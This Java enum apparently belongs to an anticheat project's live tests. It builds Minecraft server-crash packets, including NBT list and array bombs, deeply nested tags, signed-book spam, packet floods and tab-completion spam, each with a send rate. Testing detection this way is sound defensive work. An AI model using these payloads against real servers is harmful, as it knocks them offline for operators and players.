package com.rajozost.anticheat.live;

import com.rajozost.anticheat.live.net.Buf;
import java.nio.charset.StandardCharsets;

/** A packet that costs a server far more than its sender, and how many of it a second. */
enum CrashAttack {
    /** An item of a great many empty lists in a block placement. */
    ITEM_LISTS(0x08, 180, 300) {
        @Override
        Buf payload() {
            return place(lists(LISTS));
        }
    },
    /** The same in a click in the player's own inventory. */
    CLICK_LISTS(0x0E, 180, 300) {
        @Override
        Buf payload() {
            Buf b = new Buf().writeByte(0).writeShort(36).writeByte(0).writeShort(1).writeByte(0);
            return item(b, lists(LISTS));
        }
    },
    /** One array of 250 KB, about the most the server reads, which compresses to a few hundred bytes. */
    ITEM_ARRAY(0x08, 180, 300) {
        @Override
        Buf payload() {
            return place(array(250_000));
        }
    },
    /** Lists in lists, as deep as they are read. */
    ITEM_DEPTH(0x08, 180, 300) {
        @Override
        Buf payload() {
            Buf b = new Buf().writeByte(10).writeShort(0);
            for (int i = 0; i < 400; i++) {
                b.writeByte(10).writeShort(1).writeByte('a');
            }
            for (int i = 0; i < 401; i++) {
                b.writeByte(0);
            }
            return place(b);
        }
    },
    /** A signed book over and over. */
    BOOKS(0x17, 180, 0) {
        @Override
        Buf payload() {
            StringBuilder page = new StringBuilder();
            for (int i = 0; i < 250; i++) {
                page.append('\u20AC');
            }
            byte[] text = page.toString().getBytes(StandardCharsets.UTF_8);
            Buf b = new Buf().writeByte(10).writeShort(0).writeByte(9).writeShort(5);
            b.writeBytes("pages".getBytes(StandardCharsets.UTF_8), 0, 5).writeByte(8).writeInt(40);
            for (int i = 0; i < 40; i++) {
                b.writeShort(text.length).writeBytes(text, 0, text.length);
            }
            return item(new Buf().writeString("MC|BEdit"), b.writeByte(0));
        }
    },
    /** Small packets, as fast as the socket takes them. */
    FLOOD(0x0A, 60_000, 0) {
        @Override
        Buf payload() {
            return new Buf();
        }
    },
    /** Small packets just under what the flood rule allows. */
    CLICKS(0x0E, 190, 1_500) {
        @Override
        Buf payload() {
            return new Buf().writeByte(0).writeShort(9).writeByte(0).writeShort(1).writeByte(0).writeShort(276)
                    .writeByte(1).writeShort(0).writeByte(0);
        }
    },
    /** Tab completions of a command. */
    TABS(0x14, 180, 0) {
        @Override
        Buf payload() {
            return new Buf().writeString("/").writeBoolean(false);
        }
    },
    /** An item of a great many lists from a survival player, as a creative one sends it. */
    MODERN_ITEM_LISTS(0x37, 60, 0) {
        @Override
        Buf payload() {
            return creative(lists(LISTS));
        }
    },
    /** The same, with one array of two megabytes. */
    MODERN_ITEM_ARRAY(0x37, 60, 0) {
        @Override
        Buf payload() {
            return creative(array(2_000_000));
        }
    },
    /** A plugin message of the largest size a server reads. */
    MODERN_PAYLOAD(0x15, 60, 0) {
        @Override
        Buf payload() {
            return new Buf().writeString("test:test").writeBytes(new byte[32_000], 0, 32_000);
        }
    },
    MODERN_FLOOD(0x3C, 60_000, 0) {
        @Override
        Buf payload() {
            return new Buf().writeVarInt(0);
        }
    },
    MODERN_COMMANDS(0x0E, 60, 0) {
        @Override
        Buf payload() {
            return new Buf().writeVarInt(1).writeString("/");
        }
    };

    /** About as many as the server reads. */
    private static final int LISTS = 35_000;

    final int id;
    final int perSecond;
    final int atOnce;

    CrashAttack(int id, int perSecond, int atOnce) {
        this.id = id;
        this.perSecond = perSecond;
        this.atOnce = atOnce;
    }

    abstract Buf payload();

    boolean modern() {
        return name().startsWith("MODERN");
    }

    /** More than CrasherH lets a connection make the server unpack. */
    boolean overloads() {
        return this == ITEM_LISTS || this == CLICK_LISTS || this == ITEM_ARRAY || this == FLOOD;
    }

    private static Buf array(int bytes) {
        return new Buf().writeByte(10).writeShort(0).writeByte(7).writeShort(0).writeInt(bytes)
                .writeBytes(new byte[bytes], 0, bytes).writeByte(0);
    }

    /** {@code tag} as the custom data of a stone in a slot; since 1.20.2 the outer tag has no name. */
    private static Buf creative(Buf tag) {
        int unnamed = tag.readable() - 2;
        Buf data = new Buf().writeByte(10).writeBytes(tag.array(), 3, unnamed - 1);
        return new Buf().writeShort(36).writeVarInt(1).writeVarInt(1).writeVarInt(1).writeVarInt(0).writeVarInt(0)
                .writeVarInt(data.readable()).writeBytes(data.array(), 0, data.readable());
    }

    private static Buf lists(int count) {
        Buf b = new Buf().writeByte(10).writeShort(0).writeByte(9).writeShort(0).writeByte(9).writeInt(count);
        for (int i = 0; i < count; i++) {
            b.writeByte(0).writeInt(0);
        }
        return b.writeByte(0);
    }

    private static Buf place(Buf tag) {
        Buf b = new Buf().writeBytes(new byte[] {-1, -1, -1, -1, -1, -1, -1, -1}, 0, 8).writeByte(255);
        return item(b, tag).writeByte(0).writeByte(0).writeByte(0);
    }

    /** {@code tag} on a book and quill. */
    private static Buf item(Buf to, Buf tag) {
        return to.writeShort(386).writeByte(1).writeShort(0).writeBytes(tag.array(), 0, tag.readable());
    }
}
